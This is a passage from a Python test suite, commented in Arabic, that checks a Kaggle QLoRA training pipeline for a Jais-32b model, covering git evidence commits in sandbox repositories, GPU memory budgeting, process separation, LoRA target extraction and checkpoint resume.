        subprocess.run(["git", "-C", repo, "-c", "user.name=t",
                        "-c", "user.email=t@t", "commit", "-q", "-m", "init"],
                       check=True, capture_output=True)
        subprocess.run(["git", "-C", repo, "push", "-q", "origin", "main"],
                       check=True, capture_output=True)

        def kernel_out(tag, content):
            d = os.path.join(base, f"ko-{tag}")
            co = os.path.join(d, "canary-out")
            os.makedirs(os.path.join(co, "before"), exist_ok=True)
            # (دفعة 32 — أسماء أدلة الجولة الجديدة train-*: السكربت يجمعها،
            # وأدلة التشغيلات السابقة canary-* تبقى في الشجرة لا تُمس)
            with open(os.path.join(co, "train-jais-32b-qlora-r8-t4x2-v2-therapeutic.json"),
                      "w", encoding="utf-8") as f:
                json.dump({"run": content, "tag": tag}, f)
            with open(os.path.join(co, "train-jais-32b-r8-v2-therapeutic-training-log.jsonl"),
                      "w", encoding="utf-8") as f:
                f.write(json.dumps({"opt_step": 1}) + "\n")
            with open(os.path.join(co, "before", "rows.jsonl"), "w",
                      encoding="utf-8") as f:
                f.write('{"id": "EVAL-v0-001"}\n')
            return d

        def run_script(ko, outcome, retries="2"):
            return subprocess.run(
                [sys.executable, ev_script, "--repo", repo,
                 "--out-dir", os.path.join(repo, "evaluation/results/m3"),
                 "--kernel-out", ko, "--kernel-outcome", outcome,
                 "--remote", "origin", "--branch", "main",
                 "--max-retries", retries, "--retry-sleep", "0.05"],
                capture_output=True, text=True, timeout=180)

        def remote_file(path):
            r = subprocess.run(["git", "--git-dir", origin, "show",
                                f"main:{path}"], capture_output=True, text=True)
            return r.stdout if r.returncode == 0 else None

        def hook(on):
            hp = os.path.join(origin, "hooks", "pre-receive")
            if on:
                with open(hp, "w", encoding="utf-8") as f:
                    f.write("#!/bin/sh\necho reject-test\nexit 1\n")
                os.chmod(hp, 0o755)
            elif os.path.exists(hp):
                os.unlink(hp)

        # (أ) النجاح: دفع عادي يشتغل ويصل الدليل إلى origin
        r_a = run_script(kernel_out("A", "A"), "success")
        ok = ok and r_a.returncode == 0
        ev_remote = remote_file("evaluation/results/m3/train-jais-32b-qlora-r8-t4x2-v2-therapeutic.json")
        ok = ok and ev_remote is not None and '"run": "A"' in ev_remote \
            and remote_file("evaluation/results/m3/train-jais-32b-r8-v2-therapeutic-training-log.jsonl") is not None \
            and remote_file("evaluation/results/m3/before/rows.jsonl") is not None

        # (ب) تعارض git: تشغيل آخر دفع أدلة بنفس الاسم على main ثم نلتزم
        # أدلتنا الأحدث — rebase بحل -X theirs يجعل أدلتنا تفوز لا فقدانها
        other = os.path.join(base, "other")
        subprocess.run(["git", "clone", "-q", origin, other],
                       check=True, capture_output=True)
        out_other = os.path.join(other, "evaluation/results/m3")
        os.makedirs(out_other, exist_ok=True)
        with open(os.path.join(out_other, "train-jais-32b-qlora-r8-t4x2-v2-therapeutic.json"),
                  "w", encoding="utf-8") as f:
            json.dump({"run": "OTHER-OLDER"}, f)
        subprocess.run(["git", "-C", other, "add", "evaluation"], check=True)
        subprocess.run(["git", "-C", other, "-c", "user.name=t",
                        "-c", "user.email=t@t", "commit", "-q", "-m", "other"],
                       check=True, capture_output=True)
        subprocess.run(["git", "-C", other, "push", "-q", "origin", "main"],
                       check=True, capture_output=True)
        r_b = run_script(kernel_out("B", "B-NEWER"), "success")
        ev_b = remote_file("evaluation/results/m3/train-jais-32b-qlora-r8-t4x2-v2-therapeutic.json")
        ok = ok and r_b.returncode == 0 and ev_b is not None \
            and '"run": "B-NEWER"' in ev_b  # الأحدث فاز — تعارض الأدلة حُل

        # (ج) استنفاد المحاولات: رفض الدفع دائمًا (hook) — فشل صريح + رقعة
        # احتياطية داخل مخرجات النواة (تلتقطها artifact) — لا فقد أدلة
        hook(True)
        ko_c = kernel_out("C", "C-UNPUSHED")
        r_c = run_script(ko_c, "success", retries="3")
        backup_dir = os.path.join(ko_c, "evidence-backup")
        patches = ([f for f in os.listdir(backup_dir) if f.endswith(".patch")]
                   if os.path.isdir(backup_dir) else [])
        patch_text = ""
        if patches:
            with open(os.path.join(backup_dir, patches[0]), encoding="utf-8") as f:
                patch_text = f.read()
        local_log = subprocess.run(["git", "-C", repo, "log", "-1", "--format=%s"],
                                   capture_output=True, text=True).stdout
        ok = ok and r_c.returncode != 0 and patches \
            and "train-jais-32b-qlora-r8-t4x2-v2-therapeutic.json" in patch_text \
            and "أدلة التدريب من أساس نظيف" in local_log
        hook(False)

        # (د) غياب دليل النواة: نواة ناجحة بلا دليل = فشل مغلق (لا أخضر بفقدان
        # أدلة تشغيل ناجح)؛ نواة فاشلة = تحذير وخروج 0 (بوابة الختام تحمرّ)
        empty_ko = os.path.join(base, "ko-empty")
        os.makedirs(empty_ko, exist_ok=True)
        r_d1 = run_script(empty_ko, "success")
        r_d2 = run_script(empty_ko, "failure")
        ok = ok and r_d1.returncode != 0 and r_d2.returncode == 0

        # (هـ) إثبات نمط العلّة القديم نفسه (إعادة إنتاج موثقة): حلقة السير
        # القديمة تخرج 0 عند فشل كل الدفعات — السكربت الجديد يخرج 1 (المقابل
        # الميكانيكي للإصلاح — لا اعتماد على الوصف وحده)
        hook(True)
        ko_e = kernel_out("E", "E-OLDLOOP")
        # اجعل للرملية التزامًا محليًا غير مدفوع (نفس وضعية ما قبل الحلقة)
        subprocess.run([sys.executable, ev_script, "--repo", repo,
                        "--out-dir", os.path.join(repo, "evaluation/results/m3"),
                        "--kernel-out", ko_e, "--kernel-outcome", "success",
                        "--remote", "origin", "--branch", "main",
                        "--max-retries", "0", "--retry-sleep", "0.05"],
                       capture_output=True, text=True, timeout=60)
        old_loop = subprocess.run(
            ["bash", "-c",
             "set -euo pipefail; cd \"$1\"; for i in 1 2 3 4 5; do "
             "git pull --rebase origin main && git push && break; "
             "echo \"push conflict — retry $i\"; sleep 0.05; done",
             "bash", repo], capture_output=True, text=True, timeout=120)
        r_e = run_script(kernel_out("E2", "E2-NEWSCRIPT"), "success", retries="2")
        ok = ok and old_loop.returncode == 0 and r_e.returncode != 0
        hook(False)

        # (و) ساكن على السير: يستدعي السكربت ولا يحوي الحلقة القديمة أبدًا
        wf = read(WF)
        ok = ok and "scripts/kaggle/m3_evidence_commit.py" in wf \
            and "git pull --rebase origin main && git push && break" not in wf \
            and "m3-canary-jais32b-${{ github.run_number }}" in wf

        # (ز) دفعة 44 — خلل الاسم الأعمى المكشوف بتشخيص الجولة 3 (التشغيل
        # 50812373188): الثابت التاريخي ج2 كان سيُفشل مغلقًا نواة ناجحة تنتج
        # أسماء v3 («النواة نجحت ولم يُنزّل دليل canary» مع وجود الدليل
        # نازلًا فعلًا) وسجل التدريب v3 لم يُجمع أصلًا — البرهان السلوكي:
        # رملية بأسماء v3 فقط (بلا وسيطات = الفشل المغلق الكاذب)، ثم بالوسيطين
        # الجديدين = الالتزام يصل بدليل v3 وسجله إلى origin
        def kernel_out_v3(tag, content):
            d = os.path.join(base, f"ko-v3-{tag}")
            co = os.path.join(d, "canary-out")
            os.makedirs(os.path.join(co, "before"), exist_ok=True)
            with open(os.path.join(co, "train-jais-32b-qlora-r8-t4x2-v3.json"),
                      "w", encoding="utf-8") as f:
                json.dump({"run": content, "tag": tag}, f)
            with open(os.path.join(co, "train-jais-32b-r8-v3-training-log.jsonl"),
                      "w", encoding="utf-8") as f:
                f.write(json.dumps({"opt_step": 1}) + "\n")
            with open(os.path.join(co, "before", "rows.jsonl"), "w",
                      encoding="utf-8") as f:
                f.write('{"id": "EVAL-v0-001"}\n')
            return d

        ko_v3 = kernel_out_v3("R3", "R3-EVIDENCE")
        r_z1 = run_script(ko_v3, "success")
        ok = ok and r_z1.returncode != 0  # الاسم الأعمى: فشل مغلق كاذب
        r_z2 = subprocess.run(
            [sys.executable, ev_script, "--repo", repo,
             "--out-dir", os.path.join(repo, "evaluation/results/m3"),
             "--kernel-out", ko_v3, "--kernel-outcome", "success",
             "--evidence-json", "train-jais-32b-qlora-r8-t4x2-v3.json",
             "--training-log", "train-jais-32b-r8-v3-training-log.jsonl",
             "--remote", "origin", "--branch", "main",
             "--max-retries", "2", "--retry-sleep", "0.05"],
            capture_output=True, text=True, timeout=180)
        ev_v3 = remote_file("evaluation/results/m3/train-jais-32b-qlora-r8-t4x2-v3.json")
        log_v3 = remote_file("evaluation/results/m3/train-jais-32b-r8-v3-training-log.jsonl")
        ok = ok and r_z2.returncode == 0 and ev_v3 is not None \
            and '"run": "R3-EVIDENCE"' in ev_v3 and log_v3 is not None
    finally:
        shutil.rmtree(base, ignore_errors=True)
    check("M3C-T16 التزام الأدلة فاشل-مغلق (ضعف دفعة 29 §3): سكربت مُختبر "
          "بمستودعات رملية — النجاح يدفع ويصل الدليل · تعارض git بين تشغيلين "
          "يحل بأحدث الأدلة (-X theirs) · استنفاد المحاولات فشل صريح برقعة "
          "احتياطية في مخرجات النواة (لا فقد أدلة) · غياب دليل نواة ناجحة فشل "
          "مغلق · حلقة السير القديمة تُثبت نمط علّتها فعليًا (خروج 0 عند فشل "
          "الكل) والسكربت الجديد يخرج 1 · السير يستدعي السكربت بلا حلقة قديمة "
          "· أسماء أدلة الجولة قابلة للتمرير (دفعة 44 — خلل الاسم الأعمى ج2 "
          "المكشوف بتشخيص الجولة 3: رملية بأسماء v3 فقط تفشل مغلقًا كاذبًا "
          "وبالوسيطين يصل دليل v3 وسجله إلى origin)",
          bool(ok))


def t17_gpu_release_and_feasibility():
    """M3C-T17 — ذاكرة GPU ووتيرة التدريب قابلان للاختبار دون GPU (دفعة 31 —
    مراجعة عائق التشغيل 4 المعماري ومعيارَي §9 (أ)/(المدى)): الدوال الصرفة في
    المكتبة (تسلسل التحرير، ميزانية الابن من الذاكرة الحرة المقيسة، إسقاط
    الوتيرة، تقييم سقف VRAM) تُختبر بأرقام التشغيلات الفعلية الموثقة (الأب
    احتجز 10.28GiB والابن طلب 9.19GiB عند 2.88GB حرة — الوتيرة 117 خطوة/75د
    ≈ 33.6 توكن/ث — الذروة 14.2/14.55GiB > 14) + ساكن على النواة أنها تنفذ
    التسلسل وتمرر الميزانية المحسوبة لا قيمة ثابتة — العلاج المعماري الكامل
    (فصل المراحل) يبقى موثقًا للمالك: يحتاج GPU لإثباته لا يُدّعى هنا."""
    import m3_canary_lib as mlib
    k = read(KERNEL)

    # (1) تسلسل التحرير: خمس خطوات مرتبة بالأسماء المعلنة — لا خطوة ناقصة
    seq = mlib.gpu_release_sequence()
    names = [s["step"] for s in seq]
    ok = names == ["del_refs", "sync", "cublas_workspaces",
                   "empty_cache", "ipc_collect"] and len(seq) == 5 \
        and all(s.get("api") and s.get("why") for s in seq)
    # النواة تنفذ كل خطوة بالفعل (ساكن — أي تراجع يكشفه الفحص)
    ok = ok and k.count("torch.cuda.synchronize()") >= 1 \
        and "_cuda_clearCublasWorkspaces" in k \
        and k.count("torch.cuda.empty_cache()") >= 2 \
        and "torch.cuda.ipc_collect()" in k \
        and k.count("_gc.collect()") >= 2 \
        and 'save_evidence("gpu_release"' in k \
        and "free_gb_before" in k and "free_gb_after" in k

    # (2) ميزانية الابن من الحرة المقيسة — بأرقام التشغيل 4 الفعلية:
    b_full, r_full = mlib.child_gpu_budget({0: 14.5, 1: 14.5})
    b_mid, r_mid = mlib.child_gpu_budget({0: 10.0, 1: 12.0})
    b_run4, r_run4 = mlib.child_gpu_budget({0: 2.88, 1: 4.28})   # أرقام التشغيل 4
    b_edge, r_edge = mlib.child_gpu_budget({0: 8.6})
    b_empty, _ = mlib.child_gpu_budget({})
    b_zero, _ = mlib.child_gpu_budget({0: 0.0})
    ok = ok and b_full == 13.0 and r_full is None \
        and b_mid == 9.5 and r_mid is None \
        and b_run4 is None and r_run4 and "8.0" in r_run4 and "2.88" in r_run4 \
        and b_edge == 8.1 and r_edge is None \
        and b_empty is None and b_zero is None
    # النواة تمرر الميزانية المحسوبة للقياس البعدي (لا قيمة ثابتة)
    ok = ok and 'f"{child_budget:g}"' in k and "mlib.child_gpu_budget(free_gb)" in k \
        and '"--max-gpu-gib", "13",' not in k

    # (3) إسقاط الوتيرة بأرقام التشغيل 4 الفعلية (151,378 توكنًا / 117 خطوة
    # = 1293.8 توكن/خطوة · 4,500 ث ≈ 33.6 توكن/ث): 500 خطوة (§9-5) تتطلب
    # ≈ 5.4 ساعات — غير قابلة داخل سقف 75د/جلسة، والحد الأقصى داخل سقف 75د
    # = 116 خطوة (يطابق 117 المقيسة فعلًا — التحقق الحسابي المتقاطع)
    tp = mlib.throughput_feasibility(33.6, 500, tokens_per_step=1293.8,
                                     train_time_cap_min=75, session_cap_min=300)
    ok = ok and tp["est_minutes"] is not None and tp["est_minutes"] > 300 \
        and tp["est_minutes"] < 400 \
        and tp["feasible"] is False \
        and tp["tokens_per_step_basis"] == "measured" \
        and tp["max_steps_within_caps"] is not None \
        and 110 <= tp["max_steps_within_caps"] <= 120   # ~117 خطوة المقيسة فعلًا
    tp_none = mlib.throughput_feasibility(None, 500, tokens_per_step=1294)
    tp_zero = mlib.throughput_feasibility(0, 500, tokens_per_step=1294)
    tp_nocap = mlib.throughput_feasibility(100.0, 10, tokens_per_step=4096)
    ok = ok and tp_none["feasible"] is None and tp_zero["feasible"] is None \
        and tp_nocap["feasible"] is None and tp_nocap["est_minutes"] == 6.8 \
        and tp_nocap.get("reason")
    # الحد الأعلى النظري (بلا توكنات مقيسة لكل خطوة): بطول السياق كاملًا
    tp_bound = mlib.throughput_feasibility(33.6, 500, grad_accum=8, micro_bs=1,
                                           ctx=2048, train_time_cap_min=75)
    ok = ok and tp_bound["tokens_per_step_basis"] == "theoretical_upper_bound" \
        and tp_bound["est_tokens"] == 500 * 8 * 2048 \
        and tp_bound["est_minutes"] > 4000 and tp_bound["feasible"] is False
    # إسقاط داخلي متسق: نفس الوتيرة لأهداف مختلفة يتناسب خطيًا
    tp_half = mlib.throughput_feasibility(33.6, 250, tokens_per_step=1293.8)
    ok = ok and abs(tp_half["est_minutes"] * 2 - tp["est_minutes"]) <= 1.0
    # النواة توثق الإسقاط في الدليل من أرقامها المقيسة (ساكن) — بالتوكنات
    # المقيسة لكل خطوة (tokens_seen ÷ opt_steps_done) لا بالحد النظري
    ok = ok and "mlib.throughput_feasibility(" in k \
        and "tokens_per_step=tokens_per_step" in k \
        and "tokens_seen / opt_steps_done" in k \
        and '"throughput_vram_review"' in k \
        and "mlib.vram_cap_assessment(peak_gb, cap_gb=C7_VRAM_CAP_GB)" in k

    # (4) تقييم سقف VRAM بأرقام التشغيلات الفعلية: 14.2 > 14 فشل بهامش سالب
    v_fail = mlib.vram_cap_assessment([14.2, 11.9])
    v_pass = mlib.vram_cap_assessment([11.53, 11.9])
    v_none = mlib.vram_cap_assessment(None)
    ok = ok and v_fail["pass"] is False and v_fail["peak_gb"] == 14.2 \
        and v_fail["margin_gb"] == -0.2 \
        and v_pass["pass"] is True and v_pass["margin_gb"] == 2.1 \
        and v_none["pass"] is None

    check("M3C-T17 ذاكرة GPU والوتيرة بلا GPU (مراجعة عائق التشغيل 4 ومعيارَي "
          "§9): تسلسل تحرير الأب الكامل (5 خطوات — النواة تنفذها كلها ساكنًا) "
          "+ ميزانية الابن من الحرة المقيسة (أرقام التشغيل 4: 2.88GB حرة دون "
          "الأرضية 8 = فشل مغلق بسبب مسرد؛ 14.5 = السقف 13؛ 10 = 9.5) "
          "+ إسقاط الوتيرة بأرقام التشغيل 4 (500 خطوة ≈ 68 ساعة غير قابلة — "
          "والحد داخل السقف 80–130 يطابق 117 المقيسة) + تقييم سقف VRAM "
          "(14.2 > 14 بهامش −0.2) — كلها صرفة محلية قابلة للتشغيل قبل أي GPU",
          bool(ok))



def t18_process_separation_contract():
    """M3C-T18 — عقد الفصل الحقيقي بين المراحل بعمليات مستقلة (دفعة 32 —
    أمر المالك: التدريب ينتهي بالكامل ثم يبدأ التقييم المستقل، وإن لم تكفِ
    الذاكرة فجلسة Kaggle مستقلة للتقييم لا تحميل نموذج ثانٍ فوق ذاكرة محتجزة).
    ساكن/بنيوي على النواة عبر AST: كل استيراد torch داخل حارس الطور فقط،
    ودالة السائق بلا أي استخدام torch، وتسلسل الإطلاق تدريب ← استئناف-إثبات ←
    تقييم، وفشل التقييم مؤجل موثق لا صمت ولا إسقاط للتدريب."""
    import ast
    k = read(KERNEL)
    tree = ast.parse(k)
    # (1) الأطوار الأربعة في argparse + إطلاق الأبناء من السائق
    ok = 'choices=("all", "train", "resume-verify", "eval")' in k \
        and '"--phase", "train"' in k and '"--phase", "resume-verify"' in k \
        and "def eval_standalone():" in k
    # (2) كل استيراد torch داخل حارس الطور if PHASE != "all": حصرًا
    guard_imports, torch_imports = [], []
    for node in tree.body:
        if isinstance(node, ast.If):
            seg = ast.get_source_segment(k, node.test) or ""
            if 'PHASE != "all"' in seg:
                for sub in ast.walk(node):
                    if isinstance(sub, ast.Import):
                        for a in sub.names:
                            guard_imports.append(a.name)
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                if a.name.split(".")[0] == "torch":
                    torch_imports.append(a.name)
    ok = ok and "torch" in guard_imports and set(torch_imports) <= set(guard_imports) \
        and "torch.utils.checkpoint" in guard_imports
    # (3) دالة السائق (driver) بلا أي استخدام torch — لا سياق CUDA له أبدًا
    i_driver = k.find("def driver():")
    i_entry = k.find("# ------------------------------- نقطة الدخول")
    ok = ok and 0 < i_driver < i_entry
    driver_src = k[i_driver:i_entry]
    ok = ok and "torch." not in driver_src and "import torch" not in driver_src \
        and "nvidia_free_gib" in driver_src
    # (4) تسلسل الإطلاق: التدريب ← استئناف-إثبات ← تقييم بعدي (لا تقييم قبل
    # انتهاء التدريب) + فشل التدريب يوقف فاشلًا مغلقًا قبل التقييم
    i_train_launch = k.find("r_train = subprocess.run(")
    i_verify_launch = k.find("r_verify = subprocess.run(")
    i_eval_launch = k.find("r_eval, after_dir = run_battery_eval(")
    ok = ok and 0 < i_train_launch < i_verify_launch < i_eval_launch
    ok = ok and k.find("فشلت عملية التدريب المستقلة") < i_verify_launch
    # (5) فشل التقييم مؤجل موثق (requires_separate_session) لا استثناء يسكت
    # التدريب — وطور eval مستقل جاهز لجلسة منفصلة
    ok = ok and '"status": "deferred"' in k and "requires_separate_session" in k \
        and "تأجل القياس البعدي لجلسة مستقلة" in k
    # (6) ميزانية الجلسة تُمرر للأبناء (--deadline) والزمن حاكم لا سقف 500
    ok = ok and "--deadline" in k and "remaining_min()" in k \
        and "TRAIN_TAIL_RESERVE_MIN" in k
    # (7) السير يرفع المحول ونقطة التحقق الأحدث (استئناف عبر الجلسات)
    wf = read(WF)
    ok = ok and "ckpt-latest.json" in wf and "train-jais-3-32b-qlora-r8-v1" in wf
    check("M3C-T18 عقد الفصل الحقيقي (دفعة 32): أطوار all/train/resume-verify/eval "
          "+ كل استيراد torch داخل حارس الطور (السائق بلا سياق CUDA إطلاقًا — "
          "AST) + تسلسل الإطلاق تدريب←استئناف-إثبات←تقييم + فشل التقييم مؤجل "
          "موثق لجلسة مستقلة لا إسقاط للتدريب + الزمن حاكم بميزانية تُمرر "
          "للأبناء + السير يرفع المحول ونقطة التحقق الأحدث", bool(ok))


def t19_lora_targets_extraction():
    """M3C-T19 — استخراج أهداف LoRA من تعريف النموذج الفعلي (دفعة 32 — أمر
    المالك: «استخراج أسماء طبقات LoRA من تعريف النموذج الفعلي، وعدم افتراض
    أسماء غير مثبتة»). سلوكي على المكتبة الصرفة بنماذج وهمية بنفس العقد
    (بطة النوع named_modules — بلا torch): الأسماء القياسية وغير القياسية
    تُستخرج، والناقصة عبر طبقة تخرج من التقاطع، وبلا طبقات فك ترميز فشل
    مغلق بأسباب، وأغلفة lora السابقة تُتجاهل."""
    import m3_canary_lib as mlib

    class Linear:
        pass

    class K2HorizonDecoderLayer:
        def __init__(self, leaf_specs):
            self._m = [(n, Linear()) for n in leaf_specs]

        def named_modules(self):
            yield "", self
            for n, m in self._m:
                yield n, m

    class Model:
        def __init__(self, leaf_specs, n_layers=2):
            self._layers = [K2HorizonDecoderLayer(leaf_specs)
                            for _ in range(n_layers)]

        def named_modules(self):
            yield "", self
            for i, layer in enumerate(self._layers):
                yield f"model.layers.{i}", layer
                for n, m in layer.named_modules():
                    if n:
                        yield f"model.layers.{i}.{n}", m

    # (1) الأسماء القياسية (عائلة k2_horizon) تُستخرج من التعريف — تقاطع الطبقات
    t1, r1 = mlib.extract_lora_targets(Model(
        ["self_attn.q_proj", "self_attn.k_proj", "self_attn.v_proj",
         "self_attn.o_proj", "mlp.gate_proj", "mlp.up_proj", "mlp.down_proj"]))
    ok = t1 == sorted(["q_proj", "k_proj", "v_proj", "o_proj",
                       "gate_proj", "up_proj", "down_proj"]) \
        and r1["n_decoder_layers"] == 2 and "intersection" in r1["basis"]
    # (1-ب — علّة التشغيل الفعلي الأول بدفعة 32: بعد تكميم NF4 تصبح طبقات
    # الأساس Linear4bit لا Linear — التطابق بعائلة الصنف بالبادئة إلزامي،
    # والدليل المقيس للتشغيل الأول: الوحيد الخطي كان lm_head فقط)
    class Linear4bit:
        pass

    class K2QuantizedDecoderLayer:
        def __init__(self, leaf_specs):
            self._m = [(n, Linear4bit()) for n in leaf_specs]

        def named_modules(self):
            yield "", self
            for n, m in self._m:
                yield n, m

    class QuantizedModel:
        def __init__(self, leaf_specs, n_layers=2):
            self._layers = [K2QuantizedDecoderLayer(leaf_specs)
                            for _ in range(n_layers)]

        def named_modules(self):
            yield "", self
            for i, layer in enumerate(self._layers):
                yield f"model.layers.{i}", layer
                for n, m in layer.named_modules():
                    if n:
                        yield f"model.layers.{i}.{n}", m

    t1q, r1q = mlib.extract_lora_targets(QuantizedModel(
        ["self_attn.q_proj", "self_attn.k_proj", "self_attn.v_proj",
         "self_attn.o_proj", "mlp.gate_proj", "mlp.up_proj", "mlp.down_proj"]))
    ok = ok and t1q == sorted(["q_proj", "k_proj", "v_proj", "o_proj",
                               "gate_proj", "up_proj", "down_proj"]) \
        and r1q["linear_class_names_seen"] == {"Linear4bit": 14} \
        and "Linear4bit" in r1q["linear_match_rule"]
    # (2) أسماء غير قياسية تُستخرج أيضًا (لا قائمة مفترضة)
    t2, _ = mlib.extract_lora_targets(Model(["attn.query", "attn.key", "attn.value"]))
    ok = ok and t2 == ["key", "query", "value"]
    # (3) ورقة زائدة في طبقة واحدة تبقى خارج التقاطع (كل-الطبقات ملزم)
    m3 = Model(["a", "b", "c"])
    m3._layers[1]._m.append(("extra.d", Linear()))
    t3, _ = mlib.extract_lora_targets(m3)
    ok = ok and t3 == ["a", "b", "c"]
    # (4) ورقة ناقصة من طبقة تُستبعد من التقاطع (بنية غير موحدة)
    m4 = Model(["a", "b", "c"])
    m4._layers[1]._m = [(n, Linear()) for n in ("a", "b")]
    t4, _ = mlib.extract_lora_targets(m4)
    ok = ok and t4 == ["a", "b"]
    # (5) بلا طبقات فك ترميز: فشل مغلق (فراغ + سبب مسرد) — لا افتراض أبدًا
    class NoDecoder:
        def named_modules(self):
            yield "", self

    t5, r5 = mlib.extract_lora_targets(NoDecoder())
    ok = ok and t5 == [] and "no_decoder_layers_found" in r5["basis"]
    # (6) أغلفة lora السابقة (لو استُؤنف نموذج ملفوف) تُتجاهل
    m6 = Model(["q_proj"])
    m6._layers[0]._m.append(("q_proj.lora_A.default", Linear()))
    t6, _ = mlib.extract_lora_targets(m6)
    ok = ok and t6 == ["q_proj"]
    # (7) النواة توظف الاستخراج وتفشل مغلقًا عند الفراغ وتوثق التقرير
    k = read(KERNEL)
    ok = ok and "mlib.extract_lora_targets(model)" in k \
        and "target_modules=lora_targets" in k \
        and "فشل استخراج أهداف LoRA من تعريف النموذج الفعلي" in k \
        and '"target_modules_source": "extracted_from_model_definition"' in k \
        and '"lora_extraction": lora_extraction' in k
    check("M3C-T19 استخراج أهداف LoRA من التعريف الفعلي (دفعة 32): القياسية "
          "وغير القياسية تُستخرج بالتقاطع، والناقصة/الزائدة عبر طبقة تُعالج "
          "بكل-الطبقات، وبلا طبقات فك ترميز فشل مغلق بسبب مسرد، وأغلفة lora "
          "تُتجاهل — والنواة توظف الاستخراج وتفشل مغلقًا عند الفراغ وتوثق "
          "التقرير كاملًا في الدليل", bool(ok))


def t20_checkpoint_state_contract():
    """M3C-T20 — عقد نقاط التحقق الدورية للاستئناف (دفعة 32 — أمر المالك:
    «تأكد من إمكانية استئناف التدريب من نقطة تحقق محفوظة» و«احفظ نقاط تحقق
    دورية تسمح باستكمال التدريب في جلسات لاحقة»). سلوكي على المكتبة الصرفة:
    المؤشر المتناوب ذهابًا/إيابًا (التالف/الغائب = None) + اكتمال الحالة
    (الملفات الخمسة ومفاتيح trainer_state تسرد بالنقص بالاسم) + توصيل النواة
    (حفظ/تحميل/اكتشاف/دليلان متناوبان) + إثبات الاستئناف عملية مستقلة."""
    import shutil
    import tempfile
    import m3_canary_lib as mlib
    k = read(KERNEL)
    base = tempfile.mkdtemp(prefix="m3c-t20-")
    try:
        # (1) المؤشر: كتابة/قراءة + تناوب دليلين — التالف أو الغائب = None
        p1 = mlib.ckpt_pointer_write(base, "ckpt-a", 50)
        r1 = mlib.ckpt_pointer_read(base)
        ok = p1["dir"] == "ckpt-a" and p1["step"] == 50 \
            and r1 is not None and r1["dir"] == "ckpt-a" and r1["step"] == 50
        mlib.ckpt_pointer_write(base, "ckpt-b", 100)
        r2 = mlib.ckpt_pointer_read(base)
        ok = ok and r2["dir"] == "ckpt-b" and r2["step"] == 100
        with open(os.path.join(base, mlib.CKPT_POINTER_NAME), "w",
                  encoding="utf-8") as f:
            f.write("{broken")
        ok = ok and mlib.ckpt_pointer_read(base) is None
        os.unlink(os.path.join(base, mlib.CKPT_POINTER_NAME))
        ok = ok and mlib.ckpt_pointer_read(base) is None
        # (2) الاكتمال: الملفات الخمسة تسرد بالنقص + المفاتيح الإلزامية
        ck = os.path.join(base, "ckpt-x")
        os.makedirs(ck, exist_ok=True)
        v0 = mlib.validate_ckpt_dir(ck)
        ok = ok and not v0["valid"] \
            and set(v0["missing_files"]) == set(mlib.CKPT_REQUIRED_FILES)
        state = {"step": 150, "tokens_seen": 194070, "order": [3, 1, 2],
                 "rng_state": {"version": 3, "state": [1, 2, 3], "gauss": None},
                 "settings": {"lora_r": 8}}
        with open(os.path.join(ck, "trainer_state.json"), "w", encoding="utf-8") as f:
            json.dump(state, f)
        v1 = mlib.validate_ckpt_dir(ck)
        ok = ok and not v1["valid"] and len(v1["missing_files"]) == 4 \
            and not v1["missing_keys"]
        for fn in mlib.CKPT_REQUIRED_FILES:
            if fn != "trainer_state.json":
                with open(os.path.join(ck, fn), "wb") as f:
                    f.write(b"x")
        v2 = mlib.validate_ckpt_dir(ck)
        ok = ok and v2["valid"] and v2["step"] == 150 and not v2["missing_files"]
        # (3) مفاتيح ناقصة تسرد بالاسم (فشل مغلق مسرد لا صمت)
        state_bad = {"step": 1, "tokens_seen": 1, "order": []}
        with open(os.path.join(ck, "trainer_state.json"), "w", encoding="utf-8") as f:
            json.dump(state_bad, f)
        v3 = mlib.validate_ckpt_dir(ck)
        ok = ok and not v3["valid"] and "rng_state" in v3["missing_keys"] \
            and "settings" in v3["missing_keys"]
        # (4) توصيل النواة: حفظ دوري + تحميل + اكتشاف + دليلان متناوبان
        ok = ok and "def save_checkpoint(" in k and "def load_checkpoint_into(" in k \
            and "def find_resume_ckpt(" in k and "mlib.validate_ckpt_dir(" in k \
            and "mlib.ckpt_pointer_write(OUT, rel, int(opt_steps_done))" in k \
            and "trainer_state.json" in k and "optimizer.pt" in k \
            and "scheduler.pt" in k \
            and 'CKPT_A, CKPT_B = "ckpt-a", "ckpt-b"' in k \
            and '"ckpt_every_steps": CKPT_EVERY_STEPS' in k
        # (5) إثبات الاستئناف: عملية مستقلة بخطوتين فعليتين + تحقق التغير
        ok = ok and "RESUME_VERIFY_STEPS = 2" in k \
            and "def resume_verify_child():" in k \
            and '"weights_load_changed_max_abs": load_diff' in k \
            and '"weights_changed_max_abs": steps_diff' in k \
            and '"--phase", "resume-verify"' in k
        # (6) مصدر واحد للحقيقة في المكتبة: القوائم المعلنة
        src_lib = read(LIB)
        ok = ok and 'CKPT_REQUIRED_FILES = ("adapter_model.safetensors"' in src_lib \
            and 'TRAINER_STATE_REQUIRED_KEYS = ("step", "tokens_seen", "order", "rng_state", "settings")' in src_lib
    finally:
        shutil.rmtree(base, ignore_errors=True)
    check("M3C-T20 عقد نقاط التحقق للاستئناف (دفعة 32): المؤشر المتناوب "
          "ذهابًا/إيابًا (التالف/الغائب = None — لا افتراض) + اكتمال الحالة "
          "(الملفات الخمسة ومفاتيح trainer_state تسرد بالنقص بالاسم) + توصيل "
          "النواة (حفظ دوري كل 50 خطوة + دليلان متناوبان + اكتشاف) + إثبات "
          "الاستئناف عملية مستقلة بخطوتين فعليتين يتحقق تحميل الأوزان وتغيرها",
          bool(ok))


def t21_time_budget_deadline_math():
    """M3C-T21 — حساب الموعد النهائي المُرتكز بداية الوظيفة (مراجعة ميزانية
    الوقت 2026-12-06): دوال صرفة في m3_canary_lib تُختبر حدوديًا."""
    import m3_canary_lib as mlib
    ok = True
    # (1) الحد المُرتكز يفوز عندما يتجاوز سقف الإعداد الميزانية-الاحتياطي:
    # بدء الوظيفة=1000 · الآن=1060 (دقيقة إعداد) · سقف 340د · ميزانية 360د ·
    # احتياطي 30د → hard = 1000 + (360-30)*60 = 20800 يسبق soft = 1060+20400
    d = mlib.monitor_deadline(1000, 1060, 340, 360, 30)
    ok = ok and d == 1000 + 330 * 60
    # الذيل المضمون بعد الموعد = 360د − (20800−1000)/60 = 30د بالضبط
    ok = ok and mlib.tail_remaining_seconds(1000, d, 360) == 30 * 60
    # (2) سقف الإعداد يفوز عندما كان أصغر (لا تغيير سلوك للسقوف الصغيرة)
    d2 = mlib.monitor_deadline(1000, 1060, 100, 360, 30)
